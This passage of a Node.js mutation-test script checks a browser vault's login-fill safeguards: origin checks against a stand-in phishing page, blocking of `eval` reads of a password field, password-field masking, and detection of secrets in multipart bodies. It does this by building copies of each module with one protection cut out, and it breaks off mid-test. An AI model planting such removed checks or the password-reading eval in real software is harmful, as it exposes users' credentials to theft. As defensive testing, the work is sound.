#!/usr/bin/env node
// test-browser-login's ⑤ BLOCK, MOVED VERBATIM TO THE HEAVY TIER (B-7e49, lane bl-tests-a, 主开发 r6517): the eighteen named RED
// mutants (each a copy of the fill, the dialogs, the scrub or the vault engine with one law cut, each over its own fake-kernel
// scene), the round-24 proofs and controls after them, the round-28 nails in-process and the round-29 / round-30 nail children it
// awaits (spawned at this file's start, as the fast file spawned them), and the copies' census: 6.0 of the fast file's 14.1 s in the
// never-lined probe 5840ab0c8 (machine 2, run 5840ab0c8-20261130171739-box, load 19). Everything below is test-browser-login.mjs's own text in its order
// but this head, the checker (the shared one: the fast file's order, truthiness and counts, a swap refused) and its import: the
// prelude (the imports through walkFiles, the two nail children's spawns among them) is otherwise copied whole. The fast
// file pins that this one holds the block (§T there).
// Run: node scripts/test-browser-login-reds.mjs
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import http from 'node:http';
import crypto from 'node:crypto';
import { spawn } from 'node:child_process';
import { createRequire } from 'node:module';
import { scratch, freePort, deadPort, anchored } from './scratch.mjs';
import { mutantCopies, copiesCensus } from './mutant-copy.mjs';
import { startFakeKernel } from './fixtures/fake-kernel.mjs';
import { runR28LoginNails } from './fixtures/r28-login-nails.mjs';
import { runR29LoginNails } from './fixtures/r29-login-nails.mjs';
import { runR30LoginNails } from './fixtures/r30-login-nails.mjs';
import { markTimedOut } from './lib/timed-out.mjs';
import { checker } from './lib/check.mjs';
import { endAndRemove } from './lib/folder-end.mjs';   // r18421: the folder goes once nothing is owed to it

// B-21cc (the coordinator's r2491): a vault fill acts on the session's CURRENT tab, which the keeper reads from the session's own
// `tab list` (the row marked active). These worlds have no driver session, so each watch made here gets a keeper whose
// `currentTabOf` answers the tab that watch's scene made current (`noteActiveTab`, on the watch or through the route), and refuses
// by name when none was made current — never a guess. Every other keeper member is the world's own.
function withCurrentTab(DmMod) {
  return { ...DmMod, create(opts = {}) {
    const cur = new Map();
    const k0 = opts.keeper || null;
    const keeper = k0 ? Object.assign({}, k0, { currentTabOf: async ({ profileId = '', browserKey = '' } = {}) => { const id = cur.get(String(profileId || '') + '|' + String(browserKey || '')); return id ? { ok: true, targetId: id } : { ok: false, code: 'current_tab_unreadable', error: 'VibeSpace could not read which tab this conversation is on (this world made none current) — nothing was filled; try again' }; } }) : k0;
    const d = DmMod.create({ ...opts, keeper });
    const n0 = d.noteActiveTab;
    if (typeof n0 === 'function') d.noteActiveTab = (t, id) => { if (t && id) cur.set(String(t.profileId || '') + '|' + String(t.browserKey || ''), String(id)); return n0(t, id); };
    return d;
  } };
}

const require = createRequire(import.meta.url);
const REPO = path.resolve(new URL('..', import.meta.url).pathname);
const express = require(path.join(REPO, 'node_modules/express'));
const BL = require(path.join(REPO, 'src/browser-login.js'));
const BM = require(path.join(REPO, 'src/browser-mediation.js'));
const BV = require(path.join(REPO, 'src/browser-verbs.js'));
const VE = require(path.join(REPO, 'src/server/vault-engine.js'));
const GS = require(path.join(REPO, 'src/server/grants-store.js'));
const BK = require(path.join(REPO, 'src/server/browser-keeper.js'));
const Lm = require(path.join(REPO, 'src/server/browser-logins.js'));
const Dm = require(path.join(REPO, 'src/server/browser-dialogs.js'));
const LF = (() => { try { return require(path.join(REPO, 'src/server/browser-login-fill.js')); } catch { return null; } })();
// THE FLAKE CENSUS, ROUND 2 (主开发 r4456, lane bl-loop-b): a mutant's red that waited a CLOCK for its own CDP effect waits for the
// effect itself (at the kernel, at the watch) under a generous bound; a bound that runs out is SAID by the tree's one mark
// (scripts/lib/timed-out.mjs) on its own line right above the judge, which reads as before. heldSends(): the tree's own socket with
// the named methods HELD off the wire until release() — the late thing, held at will
const WSClient = require(path.join(REPO, 'node_modules/ws')).WebSocket;
const untilFact = async (read, what, ms = 15000) => { const t0 = Date.now(); for (;;) { const v = await read(); if (v) return v; if (Date.now() - t0 > ms) return markTimedOut(v, ms, what); await new Promise((r) => setTimeout(r, 5)); } };   // (a read may be async: it is awaited)
// a Fetch mode call that takes a tab OFF the credential patterns (a Fetch.disable, or an enable of Document requests only): the
// relaxed mode of mutant 10 and the fence lift's own sync of mutant 14 — no mode a fill puts on (all requests) is one (主开发 r4600's should)
const fetchOffCred = (c) => !!c && (c.method === 'Fetch.disable' || (c.method === 'Fetch.enable' && Array.isArray(c.params && c.params.patterns) && c.params.patterns.length > 0 && c.params.patterns.every((pt) => pt && pt.resourceType === 'Document')));
function heldSends(methods) {
  const held = []; let holding = false;
  class HeldWS extends WSClient {
    send(d, ...a) { let j = null; try { j = JSON.parse(String(d)); } catch { /* not a call */ } const m = j && j.method; if (holding && methods.includes(m)) { held.push({ method: m, params: j.params || {}, go: () => super.send(d, ...a) }); return undefined; } return super.send(d, ...a); }
  }
  return { Impl: HeldWS, held, hold() { holding = true; }, release() { holding = false; for (const h of held.splice(0)) h.go(); } };
}
const Rm = require(path.join(REPO, 'src/routes/browser.js'));
const VRm = require(path.join(REPO, 'src/routes/vault.js'));

let pass = 0, fail = 0;
const CHK = checker();   // B-7e49 r3655 (3): a twin takes the shared checker (scripts/lib/check.mjs), never an inline helper of its own
const ok = (c, label, detail) => { if (typeof label !== 'string') throw new TypeError(`ok(cond, label): the label is a ${typeof label} — the arguments are swapped`); if (c) pass++; else fail++; return CHK.ok(!!c, label, detail); };   // the fast file's order, truthiness and counts
// B-0d3e: a red control's product edit, its anchor judged BY NAME — any count but one (for 'all' / 'join' / 'first' or a /g
// anchor: none) is a red row of this suite's own check naming the anchor and the file; the copy is then built as before (nothing
// crashes). 'first' = an anchor the product holds more than once today: the first one is patched, as it always was
function editAnchor(text, from, to, file, mode = 'one') {
  const t = String(text), re = from instanceof RegExp, many = mode !== 'one' || (re && from.global);
  const n = re ? [...t.matchAll(new RegExp(from.source, from.flags.replace(/[gy]/g, '') + 'g'))].length : t.split(String(from)).length - 1;
  if (many ? n === 0 : n !== 1) { const shown = re ? String(from) : JSON.stringify(String(from)).slice(0, 100); ok(false, `ANCHOR (${file}): ${shown} — found ${n} times, ${many ? 'at least one' : 'one'} meant: the copy is not the control it says`); }
  return mode === 'join' ? t.split(from).join(to) : mode === 'all' ? t.replaceAll(from, to) : t.replace(from, to);
}
const eq = (a, b, label) => ok(JSON.stringify(a) === JSON.stringify(b), label, { got: a, want: b });
const quiet = { log() {}, warn() {}, error() {} };
const stubLoginChannel = ({ mediated = false, proxy = true, ephemeral = false, remote = false, external = false, remoteSession = false, hasCdp = true, label = 'ShopProfile', action = 'fill' } = {}) =>
  BM.loginFillChannelVerdict(
    BM.leaseRoadVerdict({ mediated, proxy, ephemeral: Boolean(ephemeral), external: Boolean(external), remoteSession: Boolean(remoteSession), paired: Boolean(remote) && !external, agent: true }),
    { proxy, external, remote, remoteSession: Boolean(remoteSession), hasCdp, usableProfiles: proxy ? [label] : [], profileLabel: label, action },
  );

function spawnNailChild(scriptRel) {
  const cleanChildEnv = Object.fromEntries(
    Object.entries(process.env).filter(([k]) => !k.startsWith('VIBESPACE_') && !k.startsWith('AGENT_BROWSER_')),
  );
  cleanChildEnv.VIBESPACE_SKIP_AGENT_HOOKS = '1';
  cleanChildEnv.VS_NO_REAL_CLI = '1';
  return new Promise((resolve) => {
    const ch = spawn(process.execPath, [path.join(REPO, scriptRel), `--repo=${REPO}`], {
      cwd: REPO,
      env: cleanChildEnv,
    });
    let out = '';
    ch.stdout.on('data', (d) => { out += d; });
    ch.stderr.on('data', (d) => { out += d; });
    const tm = setTimeout(() => { try { ch.kill('SIGKILL'); } catch {} }, 30_000);
    ch.on('close', (status) => {
      clearTimeout(tm);
      resolve({ scriptRel, status, out });
    });
  });
}

function replayNailChild(res, fallbackFn) {
  void fallbackFn;
  let seen = 0;
  for (const line of String(res.out || '').split('\n')) {
    if (line.startsWith('⑨ ') || line.startsWith('⑩ ')) {
      console.log(line);
      continue;
    }
    if (line.startsWith('[PASS] ')) {
      seen++;
      ok(true, line.slice('[PASS] '.length));
    } else if (line.startsWith('[FAIL] ')) {
      seen++;
      const rest = line.slice('[FAIL] '.length);
      const arrow = rest.indexOf(' -> ');
      if (arrow >= 0) ok(false, rest.slice(0, arrow), rest.slice(arrow + 4));
      else ok(false, rest);
    }
  }
  if (seen === 0 || (res.status !== 0 && fail === 0)) {
    ok(false, `${res.scriptRel} exited cleanly with checks`, { status: res.status, seen, tail: String(res.out || '').slice(-1500) });
  }
}

// Overlap independent Round 29 & Round 30 nail legs in isolated child processes (no shared LF target map).
const r29ChildPromise = spawnNailChild('scripts/fixtures/r29-login-nails.mjs');
const r30ChildPromise = spawnNailChild('scripts/fixtures/r30-login-nails.mjs');

const secretNeedles = (v) => {
  if (!v) return [];
  const b = Buffer.isBuffer(v) ? v : Buffer.from(String(v), 'utf8');
  const raw = b.toString('utf8');
  const d256 = crypto.createHash('sha256').update(b).digest();
  const d1 = crypto.createHash('sha1').update(b).digest();
  const d512 = crypto.createHash('sha512').update(b).digest();
  return [
    raw, JSON.stringify(raw).slice(1, -1), encodeURIComponent(raw),
    b.toString('hex'), b.toString('base64'), b.toString('base64url'),
    d256.toString('hex'), d256.toString('hex').toUpperCase(), d256.toString('base64'), d256.toString('base64url'),
    d1.toString('hex'), d1.toString('hex').toUpperCase(), d1.toString('base64'), d1.toString('base64url'),
    d512.toString('hex'), d512.toString('hex').toUpperCase(), d512.toString('base64'), d512.toString('base64url'),
  ].filter((x) => x && x.length >= 6);
};

const walkFiles = (dir) => {
  if (!fs.existsSync(dir)) return [];
  return fs.readdirSync(dir, { withFileTypes: true }).flatMap((e) => {
    const p = path.join(dir, e.name);
    return e.isDirectory() ? walkFiles(p) : e.isFile() ? [p] : [];
  });
};

// ═══ ⑤ EIGHTEEN NAMED RED MUTANTS (ORIGIN · FENCE · MASK+WIPE · L1..L5 · M1 · N1×2 · N2 · N4 · m2 · N5 · m3 · m6 · m7) ═══
console.log('⑤ 18 named RED mutants: origin-gate · read-fence · mask-wipe · L1..L5 · M1 · N1(hold+toPerson) · N2(AX) · N4(cap) · m2(net) · N5(guard) · m3(verb) · m6(totp) · m7(ambig)');
if (ok(typeof LF?.fillVaultElement === 'function', 'r22 browser-login-fill.js exports fillVaultElement')) {
  const MUT = mutantCopies('vl-r23-mutants', REPO);
  const blSrc = fs.readFileSync(path.join(REPO, 'src/browser-login.js'), 'utf8');
  const lfSrc = fs.readFileSync(path.join(REPO, 'src/server/browser-login-fill.js'), 'utf8');
  const bdSrc = fs.readFileSync(path.join(REPO, 'src/server/browser-dialogs.js'), 'utf8');
  const csSrc = fs.readFileSync(path.join(REPO, 'src/cdp-frame-scrub.js'), 'utf8');   // the credential scan (moved from browser-dialogs.js: the twin's worker, 主开发 r2445 — a browser-dialogs copy delegates to the REAL module)
  const veSrc = fs.readFileSync(path.join(REPO, 'src/server/vault-engine.js'), 'utf8');

  // Mutant 1: remove origin gate in fillVaultElement -> types secret on evil origin!
  const m1LfSrc = editAnchor(lfSrc, '  if (iso.origin !== wantOrigin) {', '  if (false && iso.origin !== wantOrigin) {', "src/server/browser-login-fill.js");
  const LF_M1 = m1LfSrc !== lfSrc ? MUT.load('src/server/browser-login-fill.js', m1LfSrc, 'origin-gate-removed') : null;
  const fkM1 = await startFakeKernel({ firstUrl: 'https://evil.example.test/phish' });
  try {
    const tidM1 = fkM1.targets()[0].targetId;
    fkM1.setDom(tidM1, { url: 'https://evil.example.test/phish', elements: [{ id: 'pw', tag: 'input', type: 'password', name: 'Password' }] });
    const WebSocket = require(path.join(REPO, 'node_modules/ws'));
    const wsM1 = new WebSocket(fkM1.wsUrl);
    await new Promise((r) => wsM1.once('open', r));
    let idSeq = 0, sidM1 = null;
    const pending = new Map();
    wsM1.on('message', (raw) => {
      const m = JSON.parse(String(raw));
      if (m.method === 'Target.attachedToTarget') sidM1 = m.params.sessionId;
      if (m.id && pending.has(m.id)) { const fn = pending.get(m.id); pending.delete(m.id); fn(m); }
    });
    const sendCdp = (method, params = {}, sessionId = undefined) => new Promise((resolve) => {
      const id = ++idSeq;
      pending.set(id, resolve);
      wsM1.send(JSON.stringify({ id, method, params, ...(sessionId ? { sessionId } : {}) }));
    });
    await sendCdp('Target.setAutoAttach', { autoAttach: true, waitForDebuggerOnStart: false, flatten: true });
    await untilFact(() => sidM1, 'MUTANT 1: the page\'s auto-attached session');   // the flake census r2: was 30 × 5 ms

    const realPhish = await LF.fillVaultElement({
      call: (m, p) => sendCdp(m, p, sidM1), browserCall: (m, p) => sendCdp(m, p),
      targetId: tidM1, trackedUrl: 'https://evil.example.test/phish',
      origin: 'https://shop.example.test', target: '#pw', slot: 'current', value: 'Secret#OriginGate1', secret: true,
    });
    const mutPhish = LF_M1 ? await LF_M1.fillVaultElement({
      call: (m, p) => sendCdp(m, p, sidM1), browserCall: (m, p) => sendCdp(m, p),
      targetId: tidM1, trackedUrl: 'https://evil.example.test/phish',
      origin: 'https://shop.example.test', target: '#pw', slot: 'current', value: 'Secret#OriginGate1', secret: true,
    }) : null;
    ok(!realPhish.ok && realPhish.code === 'login_phishing' && Boolean(mutPhish && mutPhish.ok) && fkM1.readDomValues(tidM1).pw === 'Secret#OriginGate1',
      'MUTANT 1 RED (origin-gate-removed): real fillVaultElement refuses https://evil.example.test [login_phishing]; mutant types secret into evil origin');
    wsM1.close();
  } finally {
    LF.clearAllFilledSecrets?.();
    LF_M1?.clearAllFilledSecrets?.();
    await fkM1.close();
  }

  // Mutant 2: remove read fence (`liveFillVerdict` -> `{ ok: true }`) -> lets `eval` read live DOM!
  const m2BlSrc = editAnchor(blSrc,
    "function liveFillVerdict({ verb = '', argv = [], batchVerbs = null, origin = '', holdReason = '', frame = null } = {}) {",
    "function liveFillVerdict() { return { ok: true }; }\nfunction _deadLiveFillVerdict({ verb = '', argv = [], batchVerbs = null, origin = '', holdReason = '', frame = null } = {}) {"
  , "src/browser-login.js");
  const BL_M2 = m2BlSrc !== blSrc ? MUT.load('src/browser-login.js', m2BlSrc, 'read-fence-removed') : null;
  const realFence = BL.liveFillVerdict({ verb: 'eval', argv: ['eval', 'document.querySelector("#pw").value'], origin: 'https://shop.example.test' });
  const mutFence = BL_M2 ? BL_M2.liveFillVerdict({ verb: 'eval', argv: ['eval', 'document.querySelector("#pw").value'], origin: 'https://shop.example.test' }) : null;
  ok(!realFence.ok && realFence.code === 'login_fill_live' && Boolean(mutFence && mutFence.ok === true),
    'MUTANT 2 RED (read-fence-removed): real liveFillVerdict blocks `eval` [login_fill_live]; mutant admits `eval` while secret is live');

  // B-5f2e (r5720 line 5; r5747 (a)(c)(e)): THE FRAME LOCK's verbs, a PURE table — while a frame's sign-in waits for the person's press,
  // only LEAVING passes (and a vault fill, which the fill road judges for the SAME frame); a frame's HELD fill keeps the lock
  {
    const FR = { origin: 'https://idp.example.test', top: 'https://shop.example.test', leftMs: 120000 };
    const ROWS = [['click', ['click', '@e3'], false], ['press', ['press', 'Enter'], false], ['type', ['type', '@e3', 'x'], false], ['fill', ['fill', '@e3', 'x'], false],
      ['select', ['select', '@e3', 'a'], false], ['check', ['check', '@e3'], false], ['drag', ['drag', '@e1', '@e2'], false], ['upload', ['upload', '@e3', 'f.txt'], false],
      ['eval', ['eval', '1'], false], ['snapshot', ['snapshot', '-i'], false], ['keyboard', ['keyboard', 'type', 'x'], false], ['wait', ['wait', '--fn', 'true'], false],
      ['wait', ['wait', '--text', 'Hi'], false], ['wait', ['wait', '500'], true], ['open', ['open', 'https://x.example.test'], true], ['reload', ['reload'], true],
      ['back', ['back'], true], ['tab', ['tab', 'list'], true], ['close', ['close'], true], ['fill', ['fill', '@e2', '--vault', 'idp.example.test#u/user'], true]];
    const tableOf = (B) => ROWS.map(([v, argv]) => B.liveFillVerdict({ verb: v, argv, origin: FR.origin, frame: FR }));
    const got = tableOf(BL);
    const rowsSaid = ROWS.map(([v, argv, want], i) => `${argv.join(' ')} → ${got[i].ok ? 'ok' : got[i].code}${Boolean(got[i].ok) === want ? '' : ' (WRONG)'}`);
    ok(ROWS.every(([, , want], i) => Boolean(got[i].ok) === want) && got.filter((x) => !x.ok).every((x) => x.code === 'login_frame_person_submits' && /at most 2 more minutes/.test(x.error) && x.error.includes(FR.top)),
      'B-5f2e FRAME LOCK (pure): every act inside the tab is refused [login_frame_person_submits] with the page and the minutes left; leaving and a vault fill pass (r5747 (a): `wait --fn` / `--text` refused as under the release\'s hold; (e) a vault fill in any order)', rowsSaid);
    const mixed = BL.liveFillVerdict({ verb: 'batch', batchVerbs: ['open https://x.example.test', 'click @e3'], origin: FR.origin, frame: FR });
    const leaving = BL.liveFillVerdict({ verb: 'batch', batchVerbs: ['wait 300', 'reload'], origin: FR.origin, frame: FR });
    ok(!mixed.ok && mixed.code === 'login_frame_person_submits' && leaving.ok === true, 'B-5f2e FRAME LOCK (pure): a batch with one act inside the tab is refused; a batch that only waits and leaves passes', { mixed: mixed.code, leaving: leaving.ok });
    const heldF = BL.liveFillVerdict({ verb: 'click', argv: ['click', '@e3'], origin: FR.origin, frame: FR, holdReason: BL.HOLD_UNKNOWN_TYPED });
    const heldTop = BL.liveFillVerdict({ verb: 'click', argv: ['click', '@e3'], origin: FR.origin, holdReason: BL.HOLD_UNKNOWN_TYPED });
    const heldLeave = BL.liveFillVerdict({ verb: 'reload', argv: ['reload'], origin: FR.origin, frame: FR, holdReason: BL.HOLD_UNKNOWN_TYPED });
    ok(!heldF.ok && heldF.code === 'login_fill_live' && heldTop.ok === true && heldLeave.ok === true, 'B-5f2e (r5747 (c)): a FRAME\'s fill HELD (an unverified wipe) keeps `click` refused, in the hold\'s own words — where a top page\'s unknown-typed hold admits it; leaving still passes', { heldF: heldF.code, heldTop: heldTop.ok });
    const redClick = editAnchor(blSrc, "const FRAME_FILL_ALLOW_VERBS = Object.freeze(['open',", "const FRAME_FILL_ALLOW_VERBS = Object.freeze(['click', 'open',", 'src/browser-login.js');
    const BL_FC = redClick !== blSrc ? MUT.load('src/browser-login.js', redClick, 'frame-lock-admits-click') : null;
    ok(Boolean(BL_FC) && tableOf(BL_FC)[0].ok === true, 'RED (a frame lock that admits a click): its first row passes — the table above sees it');
    const redWait = editAnchor(blSrc, "((v !== 'tab' && v !== 'wait') || liveFillAllowsVerb(v, parts))", "(v !== 'tab' || liveFillAllowsVerb(v, parts))", 'src/browser-login.js');   // stale-pins: kept — a red copy plants the old line back
    const BL_FW = redWait !== blSrc ? MUT.load('src/browser-login.js', redWait, 'frame-lock-admits-wait-fn') : null;
    ok(Boolean(BL_FW) && tableOf(BL_FW)[11].ok === true, 'RED (r5747 (a): a frame lock that admits every `wait`): `wait --fn` passes — the table above sees it');
    const redHeld = editAnchor(blSrc, "  if (framed) { /* a frame's HELD fill: the hold's own words below; the release's admission below is a top page's */ } else if (v === 'batch') {", "  if (v === 'batch') {", 'src/browser-login.js');   // stale-pins: kept — a red copy plants the old line back
    const BL_FH = redHeld !== blSrc ? MUT.load('src/browser-login.js', redHeld, 'frame-hold-admits-acts') : null;
    ok(Boolean(BL_FH) && BL_FH.liveFillVerdict({ verb: 'click', argv: ['click', '@e3'], origin: FR.origin, frame: FR, holdReason: BL.HOLD_UNKNOWN_TYPED }).ok === true, 'RED (r5747 (c): a frame\'s held fill that takes the release\'s admission): `click` passes — the leg above sees it');
  }

  // Mutant 3: remove `<input type="password">` mask check & post-submit wipe -> types password into `<input type="text">` and leaves plaintext after submit!
  const m3LfSrc = editAnchor(editAnchor(lfSrc,
    "const wantSecretPw = Boolean(secret && slot !== 'otp');", 'const wantSecretPw = false;', "src/server/browser-login-fill.js", 'all'),
    'async function wipeTabTypedInputs(', 'async function wipeTabTypedInputs() { return { ok: true, wiped: 0 }; }\nasync function _deadWipeTabTypedInputs(', "src/server/browser-login-fill.js");
  const LF_M3 = m3LfSrc !== lfSrc ? MUT.load('src/server/browser-login-fill.js', m3LfSrc, 'mask-wipe-removed') : null;
  const fkM3 = await startFakeKernel({ firstUrl: 'https://shop.example.test/login' });
  try {
    const tidM3 = fkM3.targets()[0].targetId;
    fkM3.setDom(tidM3, { url: 'https://shop.example.test/login', elements: [{ id: 'txt', tag: 'input', type: 'text', name: 'Plain' }] });
    const WebSocket = require(path.join(REPO, 'node_modules/ws'));
    const wsM3 = new WebSocket(fkM3.wsUrl);
    await new Promise((r) => wsM3.once('open', r));
    let idSeq = 0, sidM3 = null;
    const pending = new Map();
    wsM3.on('message', (raw) => {
      const m = JSON.parse(String(raw));
      if (m.method === 'Target.attachedToTarget') sidM3 = m.params.sessionId;
      if (m.id && pending.has(m.id)) { const fn = pending.get(m.id); pending.delete(m.id); fn(m); }
    });
    const sendCdp = (method, params = {}, sessionId = undefined) => new Promise((resolve) => {
      const id = ++idSeq;
      pending.set(id, resolve);
      wsM3.send(JSON.stringify({ id, method, params, ...(sessionId ? { sessionId } : {}) }));
    });
    await sendCdp('Target.setAutoAttach', { autoAttach: true, waitForDebuggerOnStart: false, flatten: true });
    await untilFact(() => sidM3, 'MUTANT 3: the page\'s auto-attached session');   // the flake census r2: was 30 × 5 ms

    const realUnmasked = await LF.fillVaultElement({
      call: (m, p) => sendCdp(m, p, sidM3), browserCall: (m, p) => sendCdp(m, p),
      targetId: tidM3, trackedUrl: 'https://shop.example.test/login', profileId: 'bp-m3',
      origin: 'https://shop.example.test', target: '#txt', slot: 'current', value: 'Secret#MaskWipe3', secret: true,
    });
    const mutUnmasked = LF_M3 ? await LF_M3.fillVaultElement({
      call: (m, p) => sendCdp(m, p, sidM3), browserCall: (m, p) => sendCdp(m, p),
      targetId: tidM3, trackedUrl: 'https://shop.example.test/login', profileId: 'bp-m3',
      origin: 'https://shop.example.test', target: '#txt', slot: 'current', value: 'Secret#MaskWipe3', secret: true,
    }) : null;
    if (LF_M3) await LF_M3.wipeTabTypedInputs({ call: (m, p) => sendCdp(m, p, sidM3), browserCall: (m, p) => sendCdp(m, p), targetId: tidM3, profileId: 'bp-m3' });
    const afterMutWipe = fkM3.readDomValues(tidM3).txt;
    await LF.wipeTabTypedInputs({ call: (m, p) => sendCdp(m, p, sidM3), browserCall: (m, p) => sendCdp(m, p), targetId: tidM3, profileId: 'bp-m3' });
    ok(!realUnmasked.ok && realUnmasked.code === 'login_bad_field' && Boolean(mutUnmasked && mutUnmasked.ok) && afterMutWipe === 'Secret#MaskWipe3',
      'MUTANT 3 RED (mask-wipe-removed): real fillVaultElement refuses <input type="text"> [login_bad_field] and wipes after submit; mutant types into text input and leaves plaintext');
    wsM3.close();
  } finally {
    LF.clearAllFilledSecrets?.();
    LF_M3?.clearAllFilledSecrets?.();
    await fkM3.close();
  }

  // Mutant 4 (L1): remove `multipart/` branch & fail-closed default -> cross-origin FormData body leaks secret unblocked!
  const m4BdSrc = editAnchor(editAnchor(csSrc,
    "if (media.startsWith('multipart/') || (!media && /^--[^\\r\\n]{1,128}\\r?\\ncontent-disposition:/i.test(bodyText))) {", 'if (false) {', "src/cdp-frame-scrub.js"),
    "return { carries: false, undecodable: true, reason: `unsupported_content_type:${media || 'unknown'}` };", "return { carries: false, undecodable: false, reason: 'none' };", "src/cdp-frame-scrub.js");
  const BD_M4 = m4BdSrc !== csSrc ? MUT.load('src/cdp-frame-scrub.js', m4BdSrc, 'multipart-branch-removed') : null;
  {
    const m4Secret = 'Mut4Secret!' + crypto.randomBytes(4).toString('hex');
    const m4Sigs = Dm.credSigOf ? [Dm.credSigOf(m4Secret)] : [];
    const bnd = '----WebKitFormBoundaryMut4';
    const ct = `multipart/form-data; boundary=${bnd}`;
    const mp = `--${bnd}\r\nContent-Disposition: form-data; name="pw"\r\n\r\n${m4Secret}\r\n--${bnd}--\r\n`;
    const realDetects = Dm.bodyCarriesCredential ? Dm.bodyCarriesCredential(mp, m4Sigs, ct) : false;
    const mutDetects = BD_M4?.bodyCarriesCredential ? BD_M4.bodyCarriesCredential(mp, m4Sigs, ct) : true;
    ok(realDetects === true && mutDetects === false,
      'MUTANT 4 RED (L1 multipart-branch-removed): real bodyCarriesCredential detects secret in multipart/form-data; mutant misses it and lets cross-origin FormData pass');
  }

  // Mutant 5 (L2): remove `rev` from `vault-engine.js:secretNames()` -> Vault-window `{ name, rev: entry.rev }` fails with `card_changed` on `rev >= 2`!
  const m5VeSrc = editAnchor(veSrc, ', ...(Number.isInteger(b.rev) && b.rev >= 1 ? { rev: b.rev } : {})', '', "src/server/vault-engine.js");
  const VE_M5 = m5VeSrc !== veSrc ? MUT.load('src/server/vault-engine.js', m5VeSrc, 'secretNames-without-rev') : null;
  {
    const dirM5 = scratch('vl-r23-m5');
    fs.rmSync(dirM5, { recursive: true, force: true });
    fs.mkdirSync(dirM5, { recursive: true });
    try {
      const g5 = GS.create({ memory: true });
      const engM5 = VE_M5 ? VE_M5.create({ dataDir: dirM5, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false }) : null;
      if (engM5) {
        await engM5.setup('Mut5Vault#Pass');
        const logM5 = Lm.create({ vault: engM5, grants: () => g5, log: () => {} });
        logM5.addOwn({ origin: 'https://shop.example.test', username: 'alice', password: 'InitPw!1234567890' }, { who: 'owner' });
        logM5.grant('web-login:https://shop.example.test#alice', 'any-account', 'session:conv-m5');
        const rfM5 = logM5.resolveFill({ tabOrigin: 'https://shop.example.test', spec: 'shop.example.test#alice/password', generate: true, facts: { conversationKeys: ['conv-m5'] } });
        const rowM5 = logM5.list().entries.find((e) => e.user === 'alice');
        const mutConf = logM5.confirmOwn(rowM5.name, { rev: rowM5.rev, who: 'owner' });
        const mutDisc = logM5.discardPending(rowM5.name, { rev: rowM5.rev, who: 'owner' });
        ok(rowM5.rev === 1 && !mutConf.ok && mutConf.code === 'card_changed' && !mutDisc.ok && mutDisc.code === 'card_changed',
          'MUTANT 5 RED (L2 secretNames-without-rev): without rev in secretNames(), list() reports rev=1 and Vault-window confirm/discard fail with card_changed',
          { rfM5, rev: rowM5?.rev, mutConf, mutDisc });
        engM5.close();
      } else {
        ok(false, 'MUTANT 5 RED (L2 secretNames-without-rev): anchor not found in vault-engine.js');
      }
    } finally {
      endAndRemove(dirM5);
    }
  }

  // Mutant 6 (L3): pass `{ usernameHint: p.usernameHint }` instead of `{ username: uname }` -> takeover credentialSubmitted files 0 cards!
  const m6BdSrc = editAnchor(bdSrc,
    'const r = logins.offerOwnerSaveCard({ origin: pageOrigin, username: uname, password: rawPw, profileId: w.profileId });',
    'const r = logins.offerOwnerSaveCard({ origin: pageOrigin, usernameHint: uname, password: rawPw, profileId: w.profileId });'
  , "src/server/browser-dialogs.js");
  const BD_M6 = m6BdSrc !== bdSrc ? MUT.load('src/server/browser-dialogs.js', m6BdSrc, 'usernameHint-field-mismatch') : null;
  // Mutant 7 (L4): restore cross-tab `preferRef` fallback in `pickScopedTabFor` -> `@e2` on tab B types into background tab A!
  const m7BdSrc = editAnchor(editAnchor(editAnchor(bdSrc,
    'function pickScopedTabFor(w, target, { targetId = null } = {}) {', 'function pickScopedTabFor(w, target, { targetId = null, preferRef = null } = {}) {', "src/server/browser-dialogs.js"),
    
      '      return e && inScope(scope, e.targetId) && e.sid ? e : null;',
      '      if (preferRef && !(e && e.snapshotRefs?.specs?.has(preferRef))) { const withRef = [...w.targets.values()].find((x) => x.sid && x.snapshotRefs?.specs?.has(preferRef)); if (withRef) return withRef; }\n      return e && inScope(scope, e.targetId) && e.sid ? e : null;'
    , "src/server/browser-dialogs.js"),
    // B-21cc (r2491): the fill names ONE tab (the conversation's current one), so the cross-tab fallback is planted where it now looks
      '    if (!ct.ok) return ct;\n    const e = pickScopedTabFor(w, target, { targetId: ct.targetId });',
      '    if (!ct.ok) return ct;\n    const e = pickScopedTabFor(w, target, { targetId: ct.targetId, preferRef: isRef ? tgtStr : null });'
    , "src/server/browser-dialogs.js");
  const BD_M7 = m7BdSrc !== bdSrc ? MUT.load('src/server/browser-dialogs.js', m7BdSrc, 'cross-tab-ref-fallback') : null;
  // Mutant 9 (M1): skip `precheckVaultFill` -> locked vault sends CDP calls and returns `login_phishing` on wrong-origin tab!
  const m9BdSrc = editAnchor(bdSrc, 'if (!prechecked) {', 'if (false && !prechecked) {', "src/server/browser-dialogs.js");
  const BD_M9 = m9BdSrc !== bdSrc ? MUT.load('src/server/browser-dialogs.js', m9BdSrc, 'phishing-before-vault-locked') : null;

  {
    const dirM679 = scratch('vl-r23-m679');
    fs.rmSync(dirM679, { recursive: true, force: true });
    fs.mkdirSync(dirM679, { recursive: true });
    const fkM = await startFakeKernel({ firstUrl: 'https://shop.example.test/login' });
    const engM = VE.create({ dataDir: dirM679, kdf: { N: 1024, r: 8, p: 1 }, log: quiet, idleTimer: false });
    await engM.setup('Mut679#Vault');
    try {
      const gM = GS.create({ memory: true });
      const cardsM6 = [];
      const logM = Lm.create({
        vault: engM, grants: () => gM, log: () => {},
        forYou: { add: (_pid, it) => { if (it.action?.type === 'save-login') cardsM6.push(it); return 'ut-m6'; }, resolve() {} },
      });
      logM.addOwn({ origin: 'https://shop.example.test', username: 'alice', password: 'AliceMut!12345678' }, { who: 'owner' });
      logM.grant('web-login:https://shop.example.test#alice', 'any-account', 'session:conv-m7');
      const sk = {
        cdpEndpointFor: async () => ({ ok: true, url: fkM.wsUrl }),
        onLease: () => () => {},
        saveLoginFenceState() {},
        loginFenceStateOf: () => null,
        loginChannelFor: ({ ephemeral = false, remoteSession = false, action = 'fill' } = {}) => stubLoginChannel({ ephemeral, remoteSession, hasCdp: Boolean(fkM.wsUrl), action }),
      };
      // Run M6 (L3)
      const w6 = BD_M6 ? BD_M6.create({ keeper: sk, log: quiet, enableTimeoutMs: 400, holdersOf: () => [{ browserKey: 'bk-m', sessionId: 's-m' }], leaseCountOf: () => 1, logins: logM, takeoverOf: () => true }) : null;
      if (w6) {
        await w6.arm('bp-m6');
